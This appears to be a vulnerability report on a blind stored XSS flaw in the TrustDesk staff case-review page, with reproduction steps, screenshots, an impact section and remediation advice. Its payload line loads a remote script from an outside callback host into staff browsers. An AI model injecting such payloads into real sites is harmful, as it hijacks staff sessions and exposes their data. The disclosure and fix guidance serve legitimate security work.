## Title
Blind Stored XSS in TrustDesk Case Review

## Description
**Affected URL:** https://trustdesk.pwnedbox.site/

TrustDesk stores user-submitted report content and subsequently renders it within the staff case review interface. According to the supplied test findings, insufficient output encoding allows injected JavaScript to execute when a staff member opens the stored report. Execution in a separate administrative browser context makes this a Blind Stored XSS vulnerability.

## Steps to Reproduce

1. Navigate to https://trustdesk.pwnedbox.site/report.php.
2. Complete the required fields and enter a harmless XSS test marker in the **Report title** field.
3. Submit the report and record the generated case number.
4. Sign in to the staff workspace using an authorized lab account.
5. Open the submitted case and verify whether the test marker executes in the staff browser.
6. Record the execution evidence from your authorized test.

**Payload Used:**

```html
'"><script src=https://xss.report/c/yash0801></script>
```

## POC (Proof of Concept)

**Screenshot 1: Test Input Entered in the Report Submission Form**

<img width="959" height="502" alt="image" src="https://github.com/user-attachments/assets/0b7bfe7e-3a61-431d-a4e6-c1b6fa90d689" />
<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/8a521079-8ca7-4b50-b965-21a16ee6563f" />

**Screenshot 2: Successful Report Submission with Case Reference**

<img width="959" height="505" alt="image" src="https://github.com/user-attachments/assets/cb2d7427-0310-48c4-93af-68d874b0daea" />

**Screenshot 3: TrustDesk Staff Authentication Screen**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/1f5ad63f-36be-4a17-98fd-f8c66df22f89" />

**Screenshot 4: Stored Report Opened in the Administrative Case Viewer**

<img width="959" height="504" alt="image" src="https://github.com/user-attachments/assets/ab373d81-cb28-481e-b887-59e87a635f58" />
<img width="959" height="505" alt="image" src="https://github.com/user-attachments/assets/042bf97e-0ff0-42dc-b7ae-8bf1ed13f28b" />

**Screenshot 5: Execution Evidence Associated with the Staff Review Page**

<img width="959" height="504" alt="image" src="https://github.com/user-attachments/assets/4a30772a-6394-410f-aec5-ddbad62f569a" />

**Screenshot 6: Detailed Evidence of JavaScript Execution in the Review Context**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/fef71c88-b9d1-42f8-aefd-f34d19b06e5c" />

## Impact
- Injected JavaScript may execute within an authenticated staff member's browser.
- Unauthorized operations may be possible depending on staff permissions and existing security controls.
- Sensitive page content and script-accessible browser storage may be exposed.

## Remediation
- Apply context-aware output encoding to all report fields before rendering them in the staff interface. For PHP HTML text contexts, use `htmlspecialchars()` with appropriate flags and UTF-8 encoding.
- Treat report content as plain text, or use an allowlist-based HTML sanitizer where rich text is required.
- Avoid relying on blocked JavaScript function names or individual HTML tags as the primary XSS defense.
- Deploy a restrictive Content Security Policy and consider WAF protection as additional safeguards, not replacements for secure rendering.
